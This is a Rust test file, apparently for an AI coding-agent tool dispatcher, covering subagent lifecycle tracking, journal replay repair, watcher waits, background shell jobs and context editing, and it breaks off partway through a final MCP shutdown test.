use super::*;
use crate::persistent_runtime::{PersistentRuntimeRegistry, RuntimeHost};
use crate::{PermissionMode, SessionEventKind};
use std::collections::BTreeMap;
use std::sync::Mutex as StdMutex;
use std::sync::atomic::{AtomicUsize, Ordering};
use tempfile::tempdir;

/// A wait is the one action whose whole point is to stay in the turn. The
/// ten-second grace turned each `wait_agent` into a watch id, so a session
/// parked nine concurrent waits and learned nothing from any of them.
#[test]
fn waits_are_not_backgrounded_by_the_grace_window() {
    use serde_json::json;
    for name in ["wait_agent", "await_watchers"] {
        assert!(super::unbounded_wait(name, &json!({})), "{name}");
    }
    assert!(!super::unbounded_wait("exec", &json!({"cmd": "true"})));
    assert!(!super::unbounded_wait(
        "runtime_exec",
        &json!({"code": "1"})
    ));
}

#[test]
fn subagent_counts_partition_all_lifecycle_states() {
    let counts = [
        SubagentStatus::Running,
        SubagentStatus::Starting,
        SubagentStatus::Ready,
        SubagentStatus::WaitingForApproval,
        SubagentStatus::Stopped,
        SubagentStatus::Failed,
    ]
    .into_iter()
    .collect::<SubagentCounts>();
    assert_eq!(
        counts,
        SubagentCounts {
            running: 1,
            starting: 1,
            waiting: 0,
            inactive: 4
        }
    );
    assert_eq!(
        std::iter::empty().collect::<SubagentCounts>(),
        SubagentCounts::default()
    );
}

#[test]
fn watcher_wait_detail_names_what_a_parked_child_waits_on() {
    assert_eq!(
        watcher_wait_label("Waiting on 1 watcher(s): cargo build").as_deref(),
        Some("waiting on 1 job: cargo build")
    );
    assert_eq!(
        watcher_wait_label("Waiting on 2 watcher(s): a, b").as_deref(),
        Some("waiting on 2 jobs: a, b")
    );
    assert_eq!(
        watcher_wait_label("Waiting on 1 watcher(s)").as_deref(),
        Some("waiting on 1 job")
    );
    assert_eq!(watcher_wait_label("Resumed"), None);
}

// A valid journal can contain old watcher detail or a delayed snapshot with a
// newer wall clock. Neither may override canonical lifecycle/revision ordering.
#[test]
fn canonical_lifecycle_and_cursor_survive_legacy_snapshot_decode() {
    let mut table = SubagentTable {
        root_session_id: Uuid::new_v4(),
        max_children: 2,
        entries: HashMap::new(),
        task_names: HashMap::new(),
        parking: None,
        resume_after_restore: Vec::new(),
    };
    let mut agent = table.reserve("worker", &launch()).unwrap();
    agent.status = SubagentStatus::Ready;
    agent.lifecycle = Some(SubagentLifecycle::Ready);
    agent.detail = Some("Waiting on 1 watcher(s): old label".into());
    assert_eq!(agent.waiting_on_watchers(), None);
    let mut encoded = serde_json::to_value(&agent).unwrap();
    encoded.as_object_mut().unwrap().remove("lifecycle");
    encoded.as_object_mut().unwrap().remove("source");
    let legacy: SubagentSnapshot = serde_json::from_value(encoded).unwrap();
    assert_eq!(legacy.lifecycle(), SubagentLifecycle::WaitingOnWatchers);
    let mut newer = agent.clone();
    newer.lifecycle = Some(SubagentLifecycle::Running);
    newer.advance(Some(9));
    assert_eq!(newer.updated_at, agent.updated_at);
    agent.updated_at = newer.updated_at + chrono::Duration::hours(1);
    assert!(
        newer.supersedes(&agent),
        "revision, not delivery clock, owns ordering"
    );
    assert!(!agent.supersedes(&newer));
    assert!(
        !newer.supersedes(&newer),
        "duplicate publication is not progress"
    );
    let mut regressed = newer.clone();
    regressed.source.as_mut().unwrap().revision += 1;
    regressed.source.as_mut().unwrap().child_sequence = 0;
    assert!(
        !regressed.supersedes(&newer),
        "child watermark cannot regress"
    );
    let mut recovered = newer.clone();
    recovered.source = Some(SubagentSourceCursor {
        child_sequence: 7,
        revision: 100,
    });
    project_child_state(
        &mut recovered,
        &crate::SessionState {
            latest_sequence: 10,
            ..Default::default()
        },
    );
    assert_eq!(
        recovered.source.unwrap().revision,
        103,
        "journal repair must preserve the coordinator revision offset"
    );
}

// Durable gaps and duplicate replay are normal under bounded live delivery.
// Replaying must recover the final status without counting a completed message
// as worker completion or applying a delayed status twice.
#[tokio::test]
async fn journal_repair_recovers_dropped_child_boundaries_without_report_completion() {
    let (_directory, scratch, coordinator, root, child) = waiting_team().await;
    let mut activity = coordinator.subscribe();
    let report = coordinator
        .store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::Message {
                message_id: Uuid::new_v4(),
                actor: EventActor::Assistant,
                text: "I will run the build now.".into(),
                attachments: Vec::new(),
                status: MessageStatus::Complete,
                delivery: None,
            },
        ))
        .await
        .unwrap();
    coordinator
        .replay_child_events(child, Some(report.sequence))
        .await
        .unwrap();
    assert_eq!(
        coordinator.get(child).await.unwrap().lifecycle(),
        SubagentLifecycle::Running
    );
    let terminal = coordinator
        .store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::StatusChanged {
                status: SessionStatus::Ready,
                lifecycle: Some(SubagentLifecycle::WaitingOnWatchers),
                detail: Some("a display label, not a parser input".into()),
            },
        ))
        .await
        .unwrap();
    coordinator.replay_child_events(child, None).await.unwrap();
    let repaired = coordinator.get(child).await.unwrap();
    assert_eq!(repaired.lifecycle(), SubagentLifecycle::WaitingOnWatchers);
    assert_eq!(repaired.source.unwrap().child_sequence, terminal.sequence);
    let (parent_repair, _) = coordinator
        .activity_recovery_page(root, None, &HashMap::new())
        .await
        .unwrap();
    assert!(
        parent_repair.iter().any(|activity| matches!(activity,
        SubagentActivity::SessionEvent { event, .. } if event.id == report.id)),
        "parent report delivery must not be skipped using the newer snapshot watermark"
    );
    while activity.try_recv().is_ok() {}
    coordinator.publish_child_event(report).await;
    coordinator.publish_child_event(terminal).await;
    assert!(
        activity.try_recv().is_err(),
        "duplicate replay must not republish or regress"
    );
    assert_eq!(
        coordinator.get(child).await.unwrap().source,
        repaired.source
    );
    // A delayed actor status must not lift a stop, even with a newer journal
    // sequence. Only the authorized wake path can transition to Starting.
    for status in [SessionStatus::Stopped, SessionStatus::Running] {
        coordinator
            .store
            .append(SessionEvent::new(
                child,
                0,
                SessionEventKind::StatusChanged {
                    status,
                    lifecycle: Some(status.into()),
                    detail: None,
                },
            ))
            .await
            .unwrap();
        coordinator.replay_child_events(child, None).await.unwrap();
    }
    let stopped = coordinator.get(child).await.unwrap();
    assert_eq!(stopped.lifecycle(), SubagentLifecycle::Stopped);
    assert_eq!(stopped.status, SubagentStatus::Stopped);
    assert_eq!(
        stopped.source.unwrap().child_sequence,
        coordinator
            .store
            .state(child)
            .await
            .unwrap()
            .latest_sequence
    );
    scratch.discard().await;
}

// An idle Ready child must not query its journal on a timer. Inspect the
// forwarder's registered wakeups directly; elapsed virtual time must not wake
// it, but a dropped final boundary must still repair without closing the actor.
#[tokio::test]
async fn idle_child_forwarder_parks_and_repairs_notified_final_status() {
    struct WakeCount(AtomicUsize);
    impl std::task::Wake for WakeCount {
        fn wake(self: Arc<Self>) {
            self.0.fetch_add(1, Ordering::Relaxed);
        }
        fn wake_by_ref(self: &Arc<Self>) {
            self.0.fetch_add(1, Ordering::Relaxed);
        }
    }

    let (_directory, scratch, coordinator, _root, child) = waiting_team().await;
    let ready = coordinator
        .store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::StatusChanged {
                status: SessionStatus::Ready,
                lifecycle: Some(SubagentLifecycle::Ready),
                detail: None,
            },
        ))
        .await
        .unwrap();
    coordinator.publish_child_event(ready).await;
    let (events, event_rx) = mpsc::channel(1);
    let (repairs, repair_rx) = tokio::sync::watch::channel(0);
    let mut forwarder = Box::pin(coordinator.forward_child_events(child, event_rx, repair_rx));
    let wakes = Arc::new(WakeCount(AtomicUsize::new(0)));
    let waker = std::task::Waker::from(wakes.clone());
    assert!(
        forwarder
            .as_mut()
            .poll(&mut std::task::Context::from_waker(&waker))
            .is_pending()
    );
    tokio::time::pause();
    tokio::time::advance(Duration::from_secs(60)).await;
    assert_eq!(
        wakes.0.load(Ordering::Relaxed),
        0,
        "idle child scheduled a timed query"
    );
    tokio::time::resume();

    // No subsequent channel event or actor shutdown will reveal this suffix.
    for status in [SessionStatus::Running, SessionStatus::Ready] {
        let event = coordinator
            .store
            .append(SessionEvent::new(
                child,
                0,
                SessionEventKind::StatusChanged {
                    status,
                    lifecycle: Some(status.into()),
                    detail: None,
                },
            ))
            .await
            .unwrap();
        repairs.send_replace(event.sequence);
    }
    assert!(wakes.0.load(Ordering::Relaxed) > 0);
    let final_sequence = *repairs.borrow();
    let mut activity = coordinator.subscribe();
    let observe = async {
        loop {
            let event = activity.recv().await.unwrap();
            if matches!(event, SubagentActivity::SessionEvent { event, .. } if event.sequence == final_sequence)
            {
                break;
            }
        }
    };
    tokio::time::timeout(Duration::from_secs(5), async {
        tokio::select! {
            () = forwarder.as_mut() => panic!("live child forwarder exited"),
            () = observe => {}
        }
    })
    .await
    .unwrap();
    let agent = coordinator.get(child).await.unwrap();
    assert_eq!(agent.lifecycle(), SubagentLifecycle::Ready);
    assert_eq!(agent.source.unwrap().child_sequence, final_sequence);
    assert!(!events.is_closed(), "Ready child must remain wakeable");
    drop(events);
    forwarder.await;
    scratch.discard().await;
}

// Before durable admission, a rejected spawn is only a failed operation. It
// must release its name/slot rather than leave an unrecoverable phantom worker.
#[tokio::test]
async fn a_preadmission_start_failure_releases_the_worker_reservation() {
    let (directory, scratch, coordinator, root, _worker) = waiting_team().await;
    let child = coordinator
        .table
        .lock()
        .await
        .reserve("blocked", &launch())
        .unwrap();
    let path = child_lock_path(directory.path(), child.session_id);
    let writer = crate::SessionWriterLease::acquire(&path).unwrap();
    let mut activity = coordinator.subscribe();
    assert!(
        coordinator
            .start_reserved(child.clone(), launch(), true)
            .await
            .is_err()
    );
    assert!(activity.try_recv().is_err(), "no worker was admitted");
    assert!(coordinator.get(child.session_id).await.is_none());
    assert!(
        coordinator
            .table
            .lock()
            .await
            .reserve("blocked", &launch())
            .is_ok(),
        "a failed operation must not reserve the task name"
    );
    let (page, _) = coordinator
        .activity_recovery_page(root, None, &HashMap::new())
        .await
        .unwrap();
    assert!(!page.iter().any(|activity| matches!(activity,
        SubagentActivity::Failed { agent } if agent.session_id == child.session_id)));
    drop(writer);
    scratch.discard().await;
}

// The parent can crash before mirroring Started. The typed child manifest must
// recover the admitted worker, but registration alone is never permission to
// resume a task that did not start. Forged parentage must not expand ownership.
#[tokio::test]
async fn a_manifest_only_child_recovers_as_failed_without_automatic_resume() {
    let (directory, scratch, coordinator, root, worker) = waiting_team().await;
    let registered = coordinator
        .table
        .lock()
        .await
        .reserve("registered", &launch())
        .unwrap();
    coordinator
        .store
        .register_child_session(root, registered.session_id)
        .await
        .unwrap();
    coordinator
        .store
        .append(SessionEvent::new(
            registered.session_id,
            0,
            SessionEventKind::SubagentRegistered {
                agent: registered.clone(),
            },
        ))
        .await
        .unwrap();
    let mut forged = registered.clone();
    forged.session_id = Uuid::new_v4();
    forged.parent_session_id = worker;
    forged.task_name = "/root/worker/forged".into();
    coordinator
        .store
        .register_child_session(root, forged.session_id)
        .await
        .unwrap();
    coordinator
        .store
        .append(SessionEvent::new(
            forged.session_id,
            0,
            SessionEventKind::SubagentRegistered {
                agent: forged.clone(),
            },
        ))
        .await
        .unwrap();
    let restarted = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        coordinator.store.clone(),
    )
    .unwrap();
    let updates = restarted.restore_from_events(&[]).await.unwrap();
    let restored = restarted.get(registered.session_id).await.unwrap();
    assert_eq!(restored.lifecycle(), SubagentLifecycle::Failed);
    assert!(restored.source.unwrap().child_sequence > 0);
    assert!(
        matches!(updates.as_slice(), [SubagentActivity::Failed { agent }]
        if agent.session_id == registered.session_id)
    );
    let table = restarted.table.lock().await;
    assert!(table.resume_after_restore.is_empty());
    assert!(table.entries[&registered.session_id].commands.is_none());
    assert!(!table.entries.contains_key(&forged.session_id));
    drop(table);
    scratch.discard().await;
}

// An actor can fail validation after durable admission but before SessionStarted.
// The error must survive a crash before the parent receives its failure activity.
#[tokio::test]
async fn an_admitted_actor_start_failure_is_durable_without_a_parent_mirror() {
    let (directory, scratch, coordinator, root, _worker) = waiting_team().await;
    let mut invalid_launch = launch();
    invalid_launch.subagent_concurrency_limit = Some(0);
    let child = coordinator
        .table
        .lock()
        .await
        .reserve("invalid", &invalid_launch)
        .unwrap();
    let mut activity = coordinator.subscribe();
    coordinator
        .start_reserved(child.clone(), invalid_launch, true)
        .await
        .unwrap();
    tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            if matches!(activity.recv().await.unwrap(), SubagentActivity::Failed { agent }
                if agent.session_id == child.session_id)
            {
                break;
            }
        }
    })
    .await
    .unwrap();
    let state = coordinator.store.state(child.session_id).await.unwrap();
    assert!(state.subagent_registration.is_some());
    assert!(state.started_at.is_none());
    assert_eq!(state.status, Some(SessionStatus::Failed));
    assert!(
        state
            .status_detail
            .as_deref()
            .unwrap()
            .contains("concurrency limit")
    );
    let restarted = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        3,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        coordinator.store.clone(),
    )
    .unwrap();
    restarted.restore_from_events(&[]).await.unwrap();
    let restored = restarted.get(child.session_id).await.unwrap();
    assert_eq!(restored.lifecycle(), SubagentLifecycle::Failed);
    assert_eq!(restored.detail, state.status_detail);
    assert!(restarted.table.lock().await.resume_after_restore.is_empty());
    scratch.discard().await;
}

// Code cannot park the turn, so a nested await_watchers that answered
// "waiting" at once turned a `while running: await` loop into thousands of
// calls a second. It must block until the watcher settles.
#[tokio::test]
async fn a_nested_await_watchers_blocks_until_the_watcher_exits() {
    let directory = tempdir().unwrap();
    let session = Uuid::new_v4();
    let processes = crate::native_process::ProcessManager::default();
    let (tx, _notices) = tokio::sync::mpsc::channel(32);
    let watches = crate::watch::Watches::new(processes.clone(), tx, session);
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Claude,
        session,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        processes,
        PermissionMode::FullAccess,
    )
    .with_watches(watches)
    .with_watcher_yield(true);
    let code = "w = borg.watch(label='nap', command='sleep 1', notify_on='exit')\n\
                calls = 0\n\
                while borg.list_watchers(watch_ids=[w['watch_id']])[0]['running']:\n\
                \x20   calls += 1\n\
                \x20   r = borg.await_watchers(watch_ids=[w['watch_id']], reason='nap')\n\
                {'calls': calls, 'status': r['status']}";
    let result = dispatcher
        .call("runtime_exec", json!({"code": code, "timeout_ms": 30000}))
        .await
        .unwrap();
    assert_eq!(result["value"]["calls"], 1, "{result}");
    assert_eq!(result["value"]["status"], "watcher_update", "{result}");
}

// A runtime_exec blocked in a nested blocking call backgrounded anyway and
// handed back a fresh handle to wait on, which backgrounded again. A wrapper
// that finished holding only a nested job's handle answered `not_waiting`
// while that job still ran.
#[tokio::test]
async fn nested_blocking_calls_hold_the_runtime_and_waits_follow_the_wrapper() {
    let directory = tempdir().unwrap();
    let session = Uuid::new_v4();
    let processes = crate::native_process::ProcessManager::default();
    let (tx, _notices) = tokio::sync::mpsc::channel(32);
    let watches = crate::watch::Watches::new(processes.clone(), tx, session);
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Claude,
        session,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        processes,
        PermissionMode::FullAccess,
    )
    .with_watches(watches.clone())
    .with_watcher_yield(true);

    let nested = dispatcher.clone();
    let held = watches
        .run_action(
            "held",
            "run python",
            "runtime_exec",
            async move {
                nested
                    .call_from_command(
                        "held".into(),
                        "exec",
                        json!({"cmd": "sleep 0.5; echo done", "blocking": true}),
                        false,
                        None,
                    )
                    .await
            },
            CancellationToken::new(),
            Some(Duration::from_millis(50)),
        )
        .await
        .unwrap();
    assert!(held.get("background").is_none(), "{held}");
    assert!(held["stdout"].as_str().unwrap().contains("done"), "{held}");

    let nested = dispatcher.clone();
    let wrapper = watches
        .run_action(
            "wrapper",
            "run python",
            "runtime_exec",
            async move {
                let handle = nested
                    .call_from_command(
                        "wrapper".into(),
                        "exec",
                        json!({"cmd": "sleep 30", "async": true}),
                        false,
                        None,
                    )
                    .await;
                tokio::time::sleep(Duration::from_millis(100)).await;
                handle
            },
            CancellationToken::new(),
            Some(Duration::ZERO),
        )
        .await
        .unwrap();
    let wrapper: Uuid = serde_json::from_value(wrapper["watch_id"].clone()).unwrap();
    while watches.any_running(&[wrapper]).await {
        tokio::time::sleep(Duration::from_millis(20)).await;
    }
    let waited = dispatcher
        .call(
            "await_watchers",
            json!({"watch_ids": [wrapper], "reason": "the wrapped exec"}),
        )
        .await
        .unwrap();
    assert_eq!(waited["status"], "waiting", "{waited}");
    let inner = waited["watch_ids"].as_array().unwrap();
    assert_eq!(inner.len(), 1, "{waited}");
    assert_ne!(inner[0], json!(wrapper));
    for watcher in watches.list().await {
        if watcher.running {
            watches.stop(watcher.watch_id).await.ok();
        }
    }
}

// An exec that returns early must be the same kind of retrievable,
// cancellable job as runtime/tools; stopping it must kill the owned process.
#[tokio::test]
async fn shell_jobs_retrieve_output_and_cancel_the_owned_process() {
    let directory = tempdir().unwrap();
    let nested = directory.path().join("nested");
    std::fs::create_dir(&nested).unwrap();
    let session = Uuid::new_v4();
    let processes = crate::native_process::ProcessManager::default();
    let (tx, _notices) = tokio::sync::mpsc::channel(32);
    let watches = crate::watch::Watches::new(processes.clone(), tx, session);
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        session,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        processes.clone(),
        PermissionMode::FullAccess,
    )
    .with_watches(watches.clone());
    let result = dispatcher
        .call(
            "exec",
            json!({
                "cmd": "cd nested; printf '%s' '{\"media_type\":\"image/png\",\"data_base64\":\"AAAA\"}' > \"$BORG_ATTACHMENT_SPOOL/image.tmp\"; mv \"$BORG_ATTACHMENT_SPOOL/image.tmp\" \"$BORG_ATTACHMENT_SPOOL/image.json\"; printf '%s' \"$BORG_ATTACHMENT_SPOOL/image.json\" > spool-path; printf ready; read -r line; printf '%s' \"$line\"", "async": true
            }),
        )
        .await
        .unwrap();
    assert_eq!(result["background"], true);
    assert_eq!(
        result["watch_id"], result["session_id"],
        "one command has one identity"
    );
    assert_eq!(watches.list().await.len(), 1, "one command has one watcher");
    // Let the watcher drain an image while the command is still waiting for
    // stdin. The terminal snapshot cannot recover an already drained image.
    tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            if let Ok(path) = std::fs::read_to_string(nested.join("spool-path"))
                && !path.is_empty()
                && !Path::new(&path).exists()
            {
                break;
            }
            tokio::time::sleep(Duration::from_millis(10)).await;
        }
    })
    .await
    .expect("the watcher must drain the image before the command exits");
    // Complete the command only after its image left the spool.
    dispatcher
        .call(
            "exec",
            json!({"session_id": result["session_id"], "chars": "job-finished\n", "yield_time_ms": 0}),
        )
        .await
        .unwrap();
    let job = Uuid::parse_str(result["watch_id"].as_str().unwrap()).unwrap();
    tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            let info = watches.list_for(&[job]).await.pop().unwrap();
            if !info.running {
                let output = &info.result.unwrap()["output"];
                assert_eq!(output["stdout"], "readyjob-finished");
                let (_, images) =
                    crate::native_harness::split_tool_result_attachments(output.to_string());
                assert_eq!(images.len(), 1, "a running snapshot's image was lost");
                assert_eq!(images[0].data_base64, "AAAA");
                assert_eq!(output["cwd"], nested.to_string_lossy().as_ref());
                break;
            }
            watches.changed.notified().await;
        }
    })
    .await
    .unwrap();
    let pending = dispatcher
        .call("exec", json!({"cmd": "read -r line", "async": true}))
        .await
        .unwrap();
    let pending_job = Uuid::parse_str(pending["watch_id"].as_str().unwrap()).unwrap();
    tokio::time::timeout(Duration::from_secs(5), watches.stop(pending_job))
        .await
        .unwrap()
        .unwrap();
    let expired = tokio::time::timeout(
        Duration::from_secs(5),
        dispatcher.call("exec", json!({"session_id": pending["session_id"]})),
    )
    .await
    .expect("a cancelled startup must not leave process interactions waiting")
    .unwrap_err();
    assert!(expired.to_string().contains("unknown or expired process"));

    let mut output_events = processes.subscribe_output();
    let result = dispatcher
        .call(
            "exec",
            json!({
                "cmd": "printf started; sleep 30", "async": true
            }),
        )
        .await
        .unwrap();
    let job = Uuid::parse_str(result["watch_id"].as_str().unwrap()).unwrap();

    let process = tokio::time::timeout(Duration::from_secs(5), async {
        loop {
            let (process, bytes) = output_events.recv().await.unwrap();
            if bytes.is_some_and(|bytes| bytes.windows(7).any(|word| word == b"started")) {
                break process;
            }
        }
    })
    .await
    .unwrap();
    tokio::time::timeout(Duration::from_secs(5), watches.stop(job))
        .await
        .unwrap()
        .unwrap();
    let settled = watches.list_for(&[job]).await.pop().unwrap();
    let outcome = settled.result.unwrap();
    assert!(
        outcome["output"]["running"] == false
            || outcome["error"]
                .as_str()
                .is_some_and(|error| error.contains("cancelled")),
        "{outcome}"
    );
    assert_eq!(result["session_id"], process.to_string());
    assert!(
        processes
            .write_stdin(session, process, None, false, Some(0), Some(1024))
            .await
            .is_err(),
        "terminated process must be reaped from the live registry"
    );
    assert!(
        dispatcher
            .call(
                "exec",
                json!({"cmd": "printf should-not-run", "async": true, "blocking": true})
            )
            .await
            .unwrap_err()
            .to_string()
            .contains("cannot both be true")
    );
    let result = dispatcher
        .call(
            "exec",
            json!({
                "cmd": "sleep 0.1; printf synchronous", "async": false, "yield_time_ms": 0
            }),
        )
        .await
        .unwrap();
    assert_eq!(result["running"], false);
    assert_eq!(result["stdout"], "synchronous");
    assert!(result.get("watch_id").is_none());
}

#[tokio::test]
async fn background_click_routes_to_live_child_without_waking_dormant_child() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (_scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        8,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        Arc::new(store),
    )
    .unwrap();
    let child = coordinator
        .table
        .lock()
        .await
        .reserve("child", &launch())
        .unwrap()
        .session_id;
    coordinator.background_action(child, "action".into()).await;
    assert!(
        coordinator.table.lock().await.entries[&child]
            .commands
            .is_none()
    );
    let (tx, mut rx) = mpsc::channel(8);
    coordinator
        .table
        .lock()
        .await
        .entries
        .get_mut(&child)
        .unwrap()
        .commands = Some(tx);
    coordinator.background_action(child, "action".into()).await;
    assert!(
        matches!(rx.recv().await, Some(HostCommand::BackgroundAction { session_id, target: None, tool_call_id }) if session_id == child && tool_call_id == "action")
    );
}

#[tokio::test]
async fn live_subagent_count_tracks_lifecycle_and_descendant_scope() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (_scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        8,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        Arc::new(store),
    )
    .unwrap();
    let (child, grandchild, sibling) = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("child", &launch()).unwrap().session_id;
        let grandchild = table
            .reserve_as(child, "helper", &launch())
            .unwrap()
            .session_id;
        let sibling = table.reserve("sibling", &launch()).unwrap().session_id;
        table.entries.get_mut(&grandchild).unwrap().snapshot.status = SubagentStatus::Running;
        table
            .entries
            .get_mut(&grandchild)
            .unwrap()
            .snapshot
            .lifecycle = Some(SubagentLifecycle::Running);
        table.entries.get_mut(&sibling).unwrap().snapshot.status = SubagentStatus::Ready;
        table.entries.get_mut(&sibling).unwrap().snapshot.lifecycle =
            Some(SubagentLifecycle::Ready);
        (child, grandchild, sibling)
    };
    let mut dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        Some(coordinator.clone()),
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        root,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    assert!(
        dispatcher
            .independent_message_targets(&[
                &format!("session:{child}"),
                &format!("session:{sibling}")
            ])
            .await
    );
    assert!(
        !dispatcher
            .independent_message_targets(&["child", &format!("session:{child}")])
            .await,
        "aliases for one recipient must not execute concurrently"
    );
    assert!(!dispatcher.independent_message_targets(&["unknown"]).await);
    assert!(dispatcher.subagent_count_prompt().await.starts_with(
        "Live subagent counts — direct children: running=0, starting=1, waiting=0, inactive=1; all descendants: running=1, starting=1, waiting=0, inactive=1."
    ));
    dispatcher.actor_session_id = child;
    assert!(dispatcher.subagent_count_prompt().await.starts_with(
        "Live subagent counts — direct children: running=1, starting=0, waiting=0, inactive=0; all descendants: running=1, starting=0, waiting=0, inactive=0."
    ));
    {
        let mut table = coordinator.table.lock().await;
        table.entries.get_mut(&child).unwrap().snapshot.status = SubagentStatus::Ready;
        table.entries.get_mut(&child).unwrap().snapshot.lifecycle = Some(SubagentLifecycle::Ready);
        table.entries.get_mut(&grandchild).unwrap().snapshot.status =
            SubagentStatus::WaitingForApproval;
        table
            .entries
            .get_mut(&grandchild)
            .unwrap()
            .snapshot
            .lifecycle = Some(SubagentLifecycle::WaitingForApproval);
        table.entries.get_mut(&sibling).unwrap().snapshot.status = SubagentStatus::Failed;
        table.entries.get_mut(&sibling).unwrap().snapshot.lifecycle =
            Some(SubagentLifecycle::Failed);
    }
    dispatcher.actor_session_id = root;
    assert!(dispatcher.subagent_count_prompt().await.starts_with(
        "Live subagent counts — direct children: running=0, starting=0, waiting=0, inactive=2; all descendants: running=0, starting=0, waiting=0, inactive=3."
    ));
    // A watcher-backed child remains active, and wait times out rather than
    // claiming that no work is running or reporting its commentary as settled.
    {
        let mut table = coordinator.table.lock().await;
        let parked = &mut table.entries.get_mut(&sibling).unwrap().snapshot;
        parked.status = SubagentStatus::Ready;
        parked.lifecycle = Some(SubagentLifecycle::WaitingOnWatchers);
        parked.detail = Some("Waiting on 1 watcher(s)".into());
        parked.final_text = Some("build started".into());
        table.entries.get_mut(&grandchild).unwrap().snapshot.status = SubagentStatus::Stopped;
        table
            .entries
            .get_mut(&grandchild)
            .unwrap()
            .snapshot
            .lifecycle = Some(SubagentLifecycle::Stopped);
    }
    let prompt = dispatcher.subagent_count_prompt().await;
    assert!(prompt.contains("waiting=1, inactive=1; all descendants"));
    assert!(prompt.contains("waiting=1, inactive=2."));
    assert!(prompt.contains("parked on live watchers"));
    for agent in coordinator.list(None).await {
        coordinator.mark_seen(root, &agent).await;
    }
    let started = std::time::Instant::now();
    let result = coordinator
        .wait_for(root, Duration::from_millis(100), WaitSignals::default())
        .await
        .unwrap();
    assert!(started.elapsed() < Duration::from_secs(10));
    assert_eq!(result["reason"], "timeout");
    assert_eq!(result["changes"], json!([]));
    assert_eq!(result["working_children"], 1);
    assert_eq!(result["parked_on_watchers"], 1);
}

// Context correction remains available without exposing a context-budget signal.
#[tokio::test]
async fn context_tool_allows_edits_without_exposing_capacity() {
    let directory = tempdir().unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let (tx, mut rx) = mpsc::channel(16);
    let messages = vec![
        borg_provider::provider::ModelMessage::System {
            content: "system".into(),
        },
        borg_provider::provider::ModelMessage::user("question already answered"),
        borg_provider::provider::ModelMessage::assistant(
            Some("the answer".into()),
            None,
            None,
            Vec::new(),
        ),
    ];
    let _active = dispatcher
        .context_editor
        .begin(&messages, CodingProvider::Codex, &tx)
        .await;
    dispatcher.context_editor.open_tools().await;
    let before = dispatcher
        .call("context", json!({"op":"read"}))
        .await
        .unwrap();
    assert!(before.get("estimated_tokens").is_none());
    let edited = dispatcher
        .call("context", json!({
            "op":"edit", "revision":before["revision"],
            "edits":[{"op":"replace", "id":before["entries"][2]["id"], "text":"corrected answer"}]
        }))
        .await
        .unwrap();
    assert!(edited.get("estimated_tokens").is_none());
    let after = dispatcher
        .call("context", json!({"op":"read"}))
        .await
        .unwrap();
    assert_eq!(after["entries"][2]["text"], "corrected answer");
    assert!(after.get("estimated_tokens").is_none());
    assert!(
        matches!(rx.try_recv().unwrap(), SessionEventKind::ProviderEvent { kind, .. } if kind == "native_context_edit")
    );
}

#[tokio::test]
#[cfg(unix)]
async fn mcp_disconnect_and_shutdown_reap_the_active_runtime_worker() {
    struct ChildCleanup(i32);
    impl Drop for ChildCleanup {
        fn drop(&mut self) {
            if self.0 > 0 {
                unsafe {
                    libc::kill(self.0, libc::SIGKILL);
                }
            }
        }
    }
    for server_shutdown in [false, true] {
        let directory = tempdir().unwrap();
        let dispatcher = AgentToolDispatcher::new(
            SessionGoalTools::disconnected(),
            SessionTodoTools::disconnected(),
            None,
            crate::LspService::new(directory.path()),
            CodingProvider::Gemini,
            Uuid::new_v4(),
            false,
            None,
            None,
            directory.path().to_path_buf(),
            None,
            None,
            None,
            Vec::new(),
            None,
            crate::native_process::ProcessManager::default(),
            PermissionMode::FullAccess,
        );
        let shutdown = CancellationToken::new();
        let (mut client, server) = tokio::io::duplex(8192);
        let task = tokio::spawn(serve_agent_tool_connection(
            server,
            dispatcher.clone(),
            None,
            shutdown.clone(),
        ));
        let discovery = json!({"name":"__borg_tools", "arguments":{"provider_surface":true}});
        client
            .write_all(format!("{discovery}\n").as_bytes())
            .await
            .unwrap();
